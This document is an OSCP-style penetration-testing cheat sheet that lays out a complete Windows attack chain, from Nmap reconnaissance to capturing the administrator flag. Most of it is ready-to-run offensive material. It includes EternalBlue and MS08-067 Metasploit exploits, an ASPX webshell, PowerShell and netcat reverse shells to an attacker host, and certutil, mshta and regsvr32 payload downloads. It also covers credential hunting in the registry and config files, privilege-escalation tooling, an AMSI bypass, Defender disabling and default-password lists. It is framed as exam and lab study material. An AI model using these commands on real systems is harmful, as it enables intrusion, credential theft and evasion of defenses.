# Windows Standalone
## Complete Attack Chain: Nmap to Root Flag

> **For:** OSCP exam preparation and authorized penetration testing labs only.
> `[KALI]` = Attack machine | `[TARGET]` = Windows victim machine

---

## INDEX

| Phase | Topic | MD File |
|-------|-------|---------|
| Phase 1 | Master Decision Tree | This file |
| Phase 2 | Nmap + Recon | W1 |
| Phase 3 | Port → Service → Tool Table | This file |
| Phase 4 | SMB (445) | W1 + W2 |
| Phase 5 | IIS (80/443) | W1 + W2 |
| Phase 6 | MSSQL (1433) | W1 + W2 |
| Phase 7 | RDP (3389) | W1 + W2 |
| Phase 8 | WinRM (5985) | W1 + W2 |
| Phase 9 | Reverse Shells | W2 |
| Phase 10 | File Transfer | W2 |
| Phase 11 | MS17-010 EternalBlue | W2 |
| Phase 12 | MS08-067 | W2 |
| Phase 13 | Post-Shell Enum | W3 |
| Phase 14 | Credential Hunting | W3 |
| Phase 15 | Privilege Escalation | W3 |
| Phase 16 | Proof Capture | W3 |

---

## MASTER DECISION TREE — Nmap to Proof Flag

```
[NEW WINDOWS TARGET IP]
          │
          ▼
┌─────────────────────────────────────────┐
│  nmap -sC -sV -Pn TARGET                │  ← -Pn REQUIRED — Windows blocks ICMP
│  nmap -p- --min-rate 5000 -Pn TARGET    │  ← All ports parallel
│  nmap -sU --top-ports 100 -Pn TARGET    │  ← UDP background
└─────────────────────────────────────────┘
          │
          ▼
[nmap -sC -sV -Pn -p FOUND_PORTS TARGET]
[nmap -p 445 --script "smb-vuln-*" TARGET]
          │
          ▼
══════════ PORTS FOUND BRANCH ══════════
          │
  ┌───────┼──────┬──────┬──────┬──────┐
  │       │      │      │      │      │
 445      80    3389   5985   1433   135
 SMB     IIS    RDP   WinRM  MSSQL   RPC
  │       │      │      │      │      │
  ▼       ▼      ▼      ▼      ▼      ▼
SMBv1?  Dir   Vuln   Creds  sa:     Null
Check  brute  check  check blank   session
  │       │             │      │
  ▼       ▼             ▼      ▼
MS17?  ASPX         evil-  xp_cmd
Check  shell        winrm  shell

══════════ VULNERABILITY CHECK ══════════
          │
     ┌────┴───────────────────────┐
     │                            │
SMBv1:True               No vuln match
Win7/2008?               │
     │               ┌───┴──────────────┐
     ▼               │                  │
MS17-010          Creds found?     Misconfig?
Confirm               │                  │
VULNERABLE        WinRM/RDP/SMB    ASPX upload
     │            evil-winrm       MSSQL sa
     ▼            impacket         blank pass
EternalBlue
MSF exploit
     │
   Shell?
   YES → Post-exploit
   NO  → MS08-067 / next

══════════ SHELL RECEIVED ══════════
          │
          ▼
[whoami /all]
          │
  ┌───────┴──────────────────────────┐
  │              │                   │
  ▼              ▼                   ▼
SYSTEM      Low-priv             Service acct
  │         user                 (iis apppool)
  ▼              │                   │
Get both         │                   ▼
flags now        ▼              Web config
             SeImpersonate?     registry creds
             YES → PrintSpoofer
             NO  → cred hunting
                  │
                  ▼
          [Credential Hunt]
          Registry → Unattend
          web.config → PS hist
                  │
             Creds found?
             YES → lateral move
             NO  → privesc path
                  │
                  ▼
          [User flag captured]
                  │
                  ▼
          [Privilege Escalation]
          AlwaysInstallElevated
          Unquoted path
          Weak service perms
          Kernel exploit
                  │
                  ▼
          [SYSTEM / Admin shell]
                  │
                  ▼
          [Proof flag captured]
```

---

## NMAP WORKFLOW

`[KALI]`
```bash
# Folder structure
mkdir -p ~/oscp/machinename/{nmap,web,exploits,loot,screenshots}
cd ~/oscp/machinename

# SCAN 1 — Quick (-Pn skips ping — Windows blocks ICMP)
nmap -sC -sV -Pn -oN nmap/quick.txt TARGET_IP

# SCAN 2 — All ports (Windows has high dynamic RPC ports 49152+)
nmap -p- --min-rate 5000 -Pn -oN nmap/allports.txt TARGET_IP

# Extract ports
grep "open" nmap/allports.txt | cut -d'/' -f1 | tr '\n' ',' | sed 's/,$//'

# SCAN 3 — Targeted
nmap -sC -sV -Pn -p 135,139,445,80,3389,5985,1433 -oN nmap/targeted.txt TARGET_IP

# SCAN 4 — SMB vulnerability scripts
nmap -p 445 --script smb-vuln-ms17-010,smb-vuln-ms08-067,smb-security-mode,smb-enum-shares TARGET_IP
nmap -p 445 --script "smb-vuln-*" TARGET_IP

# SCAN 5 — UDP
sudo nmap -sU --top-ports 100 -Pn -oN nmap/udp.txt TARGET_IP

# OS detection
nmap -O -Pn TARGET_IP
```

### Reading Nmap Output
```
445/tcp  open  microsoft-ds  Windows Server 2008 R2  ← OLD = EternalBlue
3389/tcp open  ms-wbt-server Terminal Services       ← RDP = BlueKeep check
5985/tcp open  http          Microsoft HTTPAPI        ← WinRM = evil-winrm if creds
1433/tcp open  ms-sql-s      SQL Server 2008         ← MSSQL = sa blank try

nxc smb output:
SMBv1:True  ← EternalBlue candidate!
signing:False ← NTLM relay possible
domain:WORKGROUP ← standalone (not domain-joined)
```

---

## PORT → SERVICE → TOOL TABLE

| Port | Service | Tools Used | First Action | React If Found |
|------|---------|-----------|--------------|----------------|
| 135 | RPC | rpcclient, impacket | null session | user enum |
| 139 | NetBIOS | nmblookup, nbtscan | machine name | hostname confirm |
| 445 | SMB | smbclient, smbmap, nxc, enum4linux-ng | null session + vuln check | MS17-010 if SMBv1+Win2008 |
| 80/443 | IIS | curl, gobuster, ffuf, nikto | version + dir brute | ASPX upload if /uploads |
| 3389 | RDP | nmap scripts, xfreerdp | BlueKeep check | creds → xfreerdp |
| 5985/5986 | WinRM | evil-winrm, nxc | creds check | evil-winrm shell |
| 1433 | MSSQL | nmap scripts, nxc, impacket-mssqlclient | sa blank check | xp_cmdshell RCE |
| 8080/8443 | Alt Web | same as IIS | separate enum | same as HTTP |
| 161 UDP | SNMP | onesixtyone, snmpwalk | community string | user/process dump |
| 25 | SMTP | nc, smtp-user-enum | user enum | found users → spray |

---

## PORT 445 — SMB

### Decision Tree
```
[SMB Port 445]
      │
      ▼
[nxc smb TARGET — OS + SMBv1 + signing]
      │
 SMBv1:True?
 Win7/2008?
 YES ────────────── NO
  │                  │
  ▼                  ▼
MS17-010         Null session?
confirm          smbclient -N
  │              smbmap -H
VULNERABLE            │
  │              Shares + files?
  ▼                   │
EternalBlue      Creds found?
  └→ SYSTEM      → spray / reuse
```

`[KALI]`
```bash
# Fingerprint — OS + SMBv1 + signing
nxc smb TARGET_IP

# Null session
smbclient -N -L //TARGET_IP
smbmap -H TARGET_IP
nxc smb TARGET_IP -u '' -p '' --shares

# Confirm MS17-010
nmap -p 445 --script smb-vuln-ms17-010 TARGET_IP

# Authenticated enum
nxc smb TARGET_IP -u Administrator -p 'Password123' --shares
nxc smb TARGET_IP -u Administrator -p 'Password123' --users
nxc smb TARGET_IP -u Administrator -p 'Password123' --sam

# Browse share
smbclient //TARGET_IP/sharename -N
smbclient //TARGET_IP/C$ -U 'Administrator%Password123'
# Inside: ls, get, mget *, put

# enum4linux all-in-one
enum4linux-ng TARGET_IP -A | tee enum4linux.txt

# RPC null session
rpcclient -U "" -N TARGET_IP
# Inside: enumdomusers, enumdomgroups, querydominfo
```

---

## PORT 445 — MS17-010 ETERNALBLUE

### Confirm + Exploit
`[KALI]`
```bash
# Confirm
nmap -p 445 --script smb-vuln-ms17-010 TARGET_IP
# Look for: VULNERABLE

# Metasploit — 64-bit
msfconsole -q
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS TARGET_IP
set LHOST ATTACKER-IP
set LPORT 4444
set PAYLOAD windows/x64/shell_reverse_tcp
run
# → nt authority\system

# Metasploit — 32-bit fallback
use exploit/windows/smb/ms17_010_psexec
set PAYLOAD windows/shell_reverse_tcp
run

# Manual (no Metasploit)
git clone https://github.com/helviojunior/MS17-010
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER-IP LPORT=4444 -f exe -o shell.exe
rlwrap nc -lvnp 4444
python3 send_and_execute.py TARGET_IP shell.exe
```

---

## PORT 445 — MS08-067

`[KALI]`
```bash
# Confirm
nmap -p 445 --script smb-vuln-ms08-067 TARGET_IP

# Metasploit
msfconsole -q
use exploit/windows/smb/ms08_067_netapi
set RHOSTS TARGET_IP
set LHOST ATTACKER-IP
set PAYLOAD windows/shell_reverse_tcp
run
```

---

## PORT 80/443 — IIS

### Decision Tree
```
[IIS Found]
      │
      ▼
[curl -I → version]
[gobuster .aspx extension]
      │
  ┌───┼──────────────┐
  │   │              │
 6.0  7.x           8.x+
  │   │              │
  ▼   ▼              ▼
WebDAV PUT method  Upload form
CVE   check        ASPX shell
davtest cadaver
```

`[KALI]`
```bash
# Fingerprint
curl -I http://TARGET_IP
# Server: Microsoft-IIS/8.5 ← version

whatweb http://TARGET_IP

# Dir brute — IIS specific
gobuster dir \
  -u http://TARGET_IP \
  -w /usr/share/seclists/Discovery/Web-Content/IIS.fuzz.txt \
  -x aspx,asp,txt,bak,config \
  -o web/gobuster.txt -t 50

gobuster dir \
  -u http://TARGET_IP \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  -x aspx,asp,txt,html,bak

# ffuf with filter
ffuf -u http://TARGET_IP/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  -e .aspx,.asp,.txt,.bak \
  -fs 0

# nikto
nikto -h http://TARGET_IP

# WebDAV check
davtest -url http://TARGET_IP
nmap -p 80 --script http-webdav-scan TARGET_IP

# IIS 6.0 WebDAV exploit
msfconsole -q
use exploit/windows/iis/iis_webdav_scstoragepathfromurl
set RHOSTS TARGET_IP
set LHOST ATTACKER-IP
run
```

### ASPX Webshell
`[KALI]`
```bash
# Create webshell
cat > shell.aspx << 'EOF'
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<html><body>
<form method="GET"><input name="cmd" size="60"><input type="submit" value="Run"></form>
<pre><%
if(Request.QueryString["cmd"]!=null){
  Process p=new Process();
  p.StartInfo.FileName="cmd.exe";
  p.StartInfo.Arguments="/c "+Request.QueryString["cmd"];
  p.StartInfo.UseShellExecute=false;
  p.StartInfo.RedirectStandardOutput=true;
  p.Start();
  Response.Write(p.StandardOutput.ReadToEnd());
}
%></pre></body></html>
EOF

# Test after upload
curl "http://TARGET_IP/uploads/shell.aspx?cmd=whoami"

# Reverse shell via webshell
# Start listener first: rlwrap nc -lvnp 4444
curl "http://TARGET_IP/uploads/shell.aspx?cmd=powershell+-nop+-c+%22IEX(New-Object+Net.WebClient).DownloadString('http://ATTACKER-IP:8080/shell.ps1')%22"
```

---

## PORT 1433 — MSSQL

### Decision Tree
```
[MSSQL Port 1433]
        │
        ▼
[nxc mssql sa:blank]
Access? YES ─────────────────────────────┐
        │                                 │
       NO                                 ▼
        │                         [xp_cmdshell test]
[Try: sa:sa, sa:password]         EXEC xp_cmdshell 'whoami'
Windows auth: domain\user              │
-windows-auth                    YES → OS cmds → shell
                                  NO  → enable it
```

`[KALI]`
```bash
# Quick check
nxc mssql TARGET_IP -u sa -p '' --local-auth
nxc mssql TARGET_IP -u sa -p 'sa' --local-auth

# Connect
impacket-mssqlclient sa:''@TARGET_IP
impacket-mssqlclient sa:sa@TARGET_IP
impacket-mssqlclient DOMAIN/user:password@TARGET_IP -windows-auth
```

`[Inside MSSQL]`
```sql
SELECT @@version;
SELECT SYSTEM_USER;
SELECT IS_SRVROLEMEMBER('sysadmin');

EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;

EXEC xp_cmdshell 'whoami';
EXEC xp_cmdshell 'ipconfig';

EXEC xp_cmdshell 'powershell -c "(New-Object Net.WebClient).DownloadFile(''http://ATTACKER-IP:8080/shell.exe'',''C:\Temp\shell.exe'')"';
EXEC xp_cmdshell 'C:\Temp\shell.exe';
```

---

## PORT 3389 — RDP

`[KALI]`
```bash
# BlueKeep check
msfconsole -q
use auxiliary/scanner/rdp/cve_2019_0708_bluekeep
set RHOSTS TARGET_IP
run

# Connect with creds
xfreerdp /v:TARGET_IP /u:Administrator /p:'Password123' +clipboard /dynamic-resolution
xfreerdp /v:TARGET_IP /u:Administrator /pth:NTHASH /cert-ignore

# Spray (check lockout policy first!)
nxc rdp TARGET_IP -u users.txt -p passwords.txt --continue-on-success
```

---

## PORT 5985 — WINRM

`[KALI]`
```bash
# Check
nxc winrm TARGET_IP -u Administrator -p 'Password123'
# (Pwn3d!) = shell possible

# Connect
evil-winrm -i TARGET_IP -u Administrator -p 'Password123'
evil-winrm -i TARGET_IP -u Administrator -H NTHASH
evil-winrm -i TARGET_IP -u Administrator -p 'Password123' -d DOMAIN
```

`[Inside evil-winrm]`
```powershell
*Evil-WinRM* PS> upload /opt/winPEAS.exe C:\Temp\winPEAS.exe
*Evil-WinRM* PS> download C:\Users\user\Desktop\user.txt /tmp/
*Evil-WinRM* PS> Bypass-4MSI
*Evil-WinRM* PS> whoami /all
*Evil-WinRM* PS> net localgroup administrators
```

---

## REVERSE SHELLS

`[KALI]`
```bash
# Listener — always start first
rlwrap nc -lvnp 4444
rlwrap nc -lvnp 443    # blends with HTTPS

# msfvenom payloads
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER-IP LPORT=4444 -f exe -o shell64.exe
msfvenom -p windows/shell_reverse_tcp LHOST=ATTACKER-IP LPORT=4444 -f exe -o shell32.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER-IP LPORT=4444 -f aspx -o shell.aspx
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER-IP LPORT=4444 -f msi -o evil.msi
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER-IP LPORT=4444 -f dll -o evil.dll
```

`[TARGET]`
```powershell
# PowerShell reverse shell (most reliable)
powershell -nop -c "$client=New-Object System.Net.Sockets.TCPClient('ATTACKER-IP',4444);$stream=$client.GetStream();[byte[]]$bytes=0..65535|%{0};while(($i=$stream.Read($bytes,0,$bytes.Length)) -ne 0){$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&1|Out-String);$sendback2=$sendback+'PS '+(pwd).Path+'> ';$sendbyte=([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

```cmd
rem CMD via nc.exe
nc.exe ATTACKER-IP 4444 -e cmd.exe
```

---

## FILE TRANSFER

`[KALI]`
```bash
# HTTP server
python3 -m http.server 8080

# SMB server
impacket-smbserver share /tmp/files -smb2support
```

`[TARGET]`
```cmd
rem certutil (built-in — no PowerShell needed)
certutil -urlcache -split -f http://ATTACKER-IP:8080/file.exe C:\Temp\file.exe

rem PowerShell download
powershell -c "(New-Object Net.WebClient).DownloadFile('http://ATTACKER-IP:8080/file.exe','C:\Temp\file.exe')"

rem From SMB share (direct run — no copy)
\\ATTACKER-IP\share\shell.exe

rem bitsadmin
bitsadmin /transfer job http://ATTACKER-IP:8080/file.exe C:\Temp\file.exe

mkdir C:\Temp
```

---

## POST-SHELL ENUM

### First 30 Seconds
`[TARGET]`
```cmd
whoami
whoami /all
hostname
ipconfig /all
systeminfo
echo %USERNAME% %USERDOMAIN%
net user
net localgroup administrators
netstat -ano
```

### Key Privileges to React To
```
SeImpersonatePrivilege   → PrintSpoofer / GodPotato → SYSTEM
SeBackupPrivilege        → read any file including SAM/NTDS
SeRestorePrivilege       → write any file
SeDebugPrivilege         → process injection / mimikatz
SeAssignPrimaryToken     → token impersonation
```

---

## CREDENTIAL HUNTING

### Decision Tree
```
[Need credentials]
        │
   ┌────┼──────────────────────────────────┐
   │    │              │                   │
   ▼    ▼              ▼                   ▼
Registry  Config      History          Setup
  │       files       files            files
  │       │           │                │
Autologon web.config  PS history      Unattend.xml
VNC creds .env        cmd history     Sysprep
PuTTY     wp-config   wmic process    Panther\
```

`[TARGET]`
```cmd
rem Autologon — plaintext credentials!
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"

rem VNC passwords
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKCU\Software\TightVNC\Server"

rem PuTTY saved sessions
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s

rem Registry password search
reg query HKLM /f password /t REG_SZ /s 2>nul
reg query HKCU /f password /t REG_SZ /s 2>nul

rem Unattend / Sysprep
type C:\Windows\Panther\Unattend.xml
type C:\Windows\Panther\Unattended.xml
type C:\Windows\System32\Sysprep\sysprep.xml
type C:\Windows\System32\Sysprep\Panther\unattend.xml

rem IIS web configs
type C:\inetpub\wwwroot\web.config
findstr /si password C:\inetpub\wwwroot\*.config 2>nul
findstr /si password C:\inetpub\wwwroot\*.php 2>nul

rem Bulk file search
findstr /si password *.txt *.xml *.ini *.config 2>nul
dir /s *pass* 2>nul
dir /s *cred* 2>nul
dir /s *.kdbx 2>nul

rem Process command lines — credentials in arguments
wmic process get name,processid,commandline 2>nul

rem Scheduled tasks
schtasks /query /fo LIST /v

rem Services running as specific users
wmic service get name,pathname,startmode,startname 2>nul
```

`[TARGET PowerShell]`
```powershell
# PowerShell history (all users)
Get-ChildItem "C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" -ErrorAction SilentlyContinue | Get-Content

# Environment vars with creds
Get-ChildItem Env: | Where-Object {$_.Name -match "pass|key|secret|token|api"}
```

---

## USER FLAG

`[TARGET]`
```cmd
rem Standard OSCP locations
type C:\Users\username\Desktop\user.txt
type C:\Users\username\Desktop\local.txt
type "C:\Documents and Settings\username\Desktop\user.txt"

rem Search all users
dir C:\Users\
dir C:\Users\*\Desktop\ 2>nul
type C:\Users\*\Desktop\user.txt 2>nul

rem Search command
dir /s /b C:\Users\*.txt 2>nul | findstr "user\|local\|flag"
```

### If Access Denied
```
[Access Denied to user.txt]
          │
          ▼
[Current user context?]
          │
  ┌───────┴───────────────┐
  │                       │
iis apppool           low-priv user
  │                       │
  ▼                       ▼
web.config → creds    SeImpersonate?
registry creds        PrintSpoofer
  │                       │
  ▼                       ▼
evil-winrm with       SYSTEM shell
found creds           → read any file
  │
  ▼
User flag!
```

---

## WINDOWS LATERAL MOVEMENT

`[TARGET]`
```cmd
rem Switch user — prompts for password
runas /user:WIN-TARGET\username cmd.exe
```

```powershell
$pass = ConvertTo-SecureString 'Password123' -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential('WIN-TARGET\username', $pass)
Start-Process cmd.exe -Credential $cred
```

`[KALI]`
```bash
# evil-winrm with found creds
evil-winrm -i TARGET_IP -u john -p 'FoundPassword'

# PsExec
impacket-psexec WIN-TARGET/Administrator:Password@TARGET_IP
impacket-wmiexec Administrator:Password@TARGET_IP
impacket-psexec Administrator@TARGET_IP -hashes :NTHASH
```

---

## PRIVILEGE ESCALATION

### Decision Tree
```
[Low-priv shell]
       │
       ▼
[whoami /priv]
       │
SeImpersonate? ── YES ─→ PrintSpoofer / GodPotato → SYSTEM
       │
      NO
       │
       ▼
[AlwaysInstallElevated?]
reg query HKLM+HKCU AlwaysInstallElevated
       │
      YES ─→ msfvenom MSI → msiexec → SYSTEM
       │
      NO
       │
       ▼
[Unquoted service path?]
wmic service get name,pathname
       │
      YES ─→ write exe to path → restart svc
       │
      NO
       │
       ▼
[Weak service permissions?]
accesschk.exe
       │
      YES ─→ sc config binpath → restart svc
       │
      NO
       │
       ▼
[Kernel exploit?]
systeminfo → windows-exploit-suggester
WinPEAS
```

### SeImpersonatePrivilege
`[KALI]`
```bash
python3 -m http.server 8080
# Serve PrintSpoofer64.exe and GodPotato-NET4.exe
```

`[TARGET]`
```cmd
rem Download
certutil -urlcache -split -f http://ATTACKER-IP:8080/PrintSpoofer64.exe C:\Temp\PS.exe
certutil -urlcache -split -f http://ATTACKER-IP:8080/GodPotato-NET4.exe C:\Temp\GP.exe

rem PrintSpoofer — interactive SYSTEM shell
C:\Temp\PS.exe -i -c cmd
C:\Temp\PS.exe -i -c powershell

rem PrintSpoofer — reverse shell
C:\Temp\PS.exe -c "C:\Temp\nc.exe ATTACKER-IP 4444 -e cmd.exe"

rem GodPotato
C:\Temp\GP.exe -cmd "cmd /c whoami"
C:\Temp\GP.exe -cmd "cmd /c C:\Temp\nc.exe ATTACKER-IP 4444 -e cmd.exe"
```

### AlwaysInstallElevated
`[TARGET]`
```cmd
rem Check — BOTH must be 1
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

`[KALI]`
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER-IP LPORT=4444 -f msi -o evil.msi
rlwrap nc -lvnp 4444
python3 -m http.server 8080
```

`[TARGET]`
```cmd
certutil -urlcache -split -f http://ATTACKER-IP:8080/evil.msi C:\Temp\evil.msi
msiexec /quiet /qn /i C:\Temp\evil.msi
```

### Unquoted Service Path
`[TARGET]`
```cmd
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /iv """" | findstr /iv "C:\Windows"
```

```powershell
Get-WmiObject Win32_Service | Where-Object {
  $_.StartMode -eq "Auto" -and $_.PathName -notmatch '"' -and $_.PathName -match ' '
} | Select-Object Name,PathName
```

```cmd
rem Place exe at writable path component
sc stop servicename
sc start servicename
```

### WinPEAS Automated Check
`[KALI]`
```bash
wget https://github.com/carlospolop/PEASS-ng/releases/latest/download/winPEASx64.exe -O /opt/winPEAS.exe
python3 -m http.server 8080
```

`[TARGET]`
```cmd
certutil -urlcache -split -f http://ATTACKER-IP:8080/winPEAS.exe C:\Temp\winPEAS.exe
C:\Temp\winPEAS.exe
```

---

## AV / DEFENDER BYPASS

`[TARGET]`
```powershell
# Check status
Get-MpComputerStatus | Select-Object RealTimeProtectionEnabled

# AMSI bypass
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# Disable Defender (needs admin)
Set-MpPreference -DisableRealtimeMonitoring $true
Set-MpPreference -ExclusionPath "C:\Temp"
```

`[TARGET cmd]`
```cmd
rem Living off the land — avoid uploading executables
certutil -urlcache -split -f http://ATTACKER-IP:8080/file.exe C:\Temp\file.exe
mshta http://ATTACKER-IP:8080/payload.hta
regsvr32 /s /n /u /i:http://ATTACKER-IP:8080/payload.sct scrobj.dll
bitsadmin /transfer job http://ATTACKER-IP:8080/file.exe C:\Temp\file.exe
```

---

## PROOF CAPTURE — OSCP FORMAT

`[TARGET]`
```cmd
rem User flag + proof
type C:\Users\username\Desktop\user.txt && whoami && hostname && ipconfig

rem Admin proof + identity
type C:\Users\Administrator\Desktop\proof.txt && whoami && hostname && ipconfig

rem Both at once
type C:\Users\*\Desktop\user.txt 2>nul
type C:\Users\Administrator\Desktop\proof.txt 2>nul
whoami && hostname && ipconfig /all
```

---

## WHAT FOUND — HOW TO REACT

| Found | React | Tool |
|-------|-------|------|
| SMBv1:True + Win2008/7 | smb-vuln-ms17-010 confirm → EternalBlue | MSF |
| WinXP/2003 SMB | MS08-067 confirm → exploit | MSF |
| IIS + /uploads | ASPX webshell create + upload | curl |
| IIS 6.0 + WebDAV | CVE-2017-7269 | MSF |
| MSSQL + sa:blank | xp_cmdshell → OS commands → shell | impacket-mssqlclient |
| WinRM + any creds | evil-winrm shell | evil-winrm |
| RDP + Win7/2008 | BlueKeep check | MSF scanner |
| SMB (Pwn3d!) | psexec SYSTEM shell | impacket-psexec |
| SeImpersonatePriv | PrintSpoofer / GodPotato → SYSTEM | PrintSpoofer.exe |
| AlwaysInstallElev | msfvenom MSI → msiexec | msfvenom |
| Registry autologon | Found plaintext password | reg query |
| web.config | Database / app credentials | type / findstr |
| PS history | Commands + passwords typed | Get-Content |
| Unquoted path | Write exe + restart service | sc / accesschk |
| Any creds found | Try on ALL services | nxc smb/winrm/rdp |

---

## DEFAULT CREDENTIALS

```
Windows:
Administrator : (blank)
Administrator : Administrator
Administrator : admin
Administrator : Password123
Administrator : P@ssw0rd

MSSQL:
sa : (blank)
sa : sa
sa : password
sa : admin

IIS Basic Auth:
admin : admin
admin : password
administrator : password
```

---

## CHECKLIST — Complete

```
RECON (W1):
[ ] nmap -Pn quick + full + targeted + SMB scripts + UDP
[ ] Windows OS version identified
[ ] SMBv1 status noted
[ ] IIS version noted
[ ] All service versions searchsploited
[ ] Attack surface map completed

EXPLOITATION (W2):
[ ] SMB: MS17-010 confirmed and exploited if applicable
[ ] SMB: MS08-067 tried on XP/2003
[ ] IIS: gobuster with .aspx extension done
[ ] IIS: ASPX webshell uploaded and tested
[ ] MSSQL: sa blank tried + xp_cmdshell attempted
[ ] WinRM: evil-winrm tried with any found creds
[ ] RDP: creds tried + BlueKeep checked
[ ] Default creds tried on all services
[ ] Credential reuse across services checked

POST-SHELL (W3):
[ ] whoami /all — privileges noted
[ ] systeminfo — OS + patches noted
[ ] Registry autologon checked
[ ] Unattend.xml locations checked
[ ] web.config checked
[ ] PowerShell history checked
[ ] wmic process commandline checked
[ ] SeImpersonatePrivilege → PrintSpoofer if found
[ ] AlwaysInstallElevated checked
[ ] WinPEAS run and reviewed

FLAGS:
[ ] User flag captured + screenshot
[ ] Admin/proof flag captured + screenshot
[ ] Proof format: flag + whoami + hostname + ipconfig
```

---

*Windows Final Master Reference — Nmap to Proof Flag*
*Series: W1 Recon → W2 Exploitation → W3 Post-Exploitation*
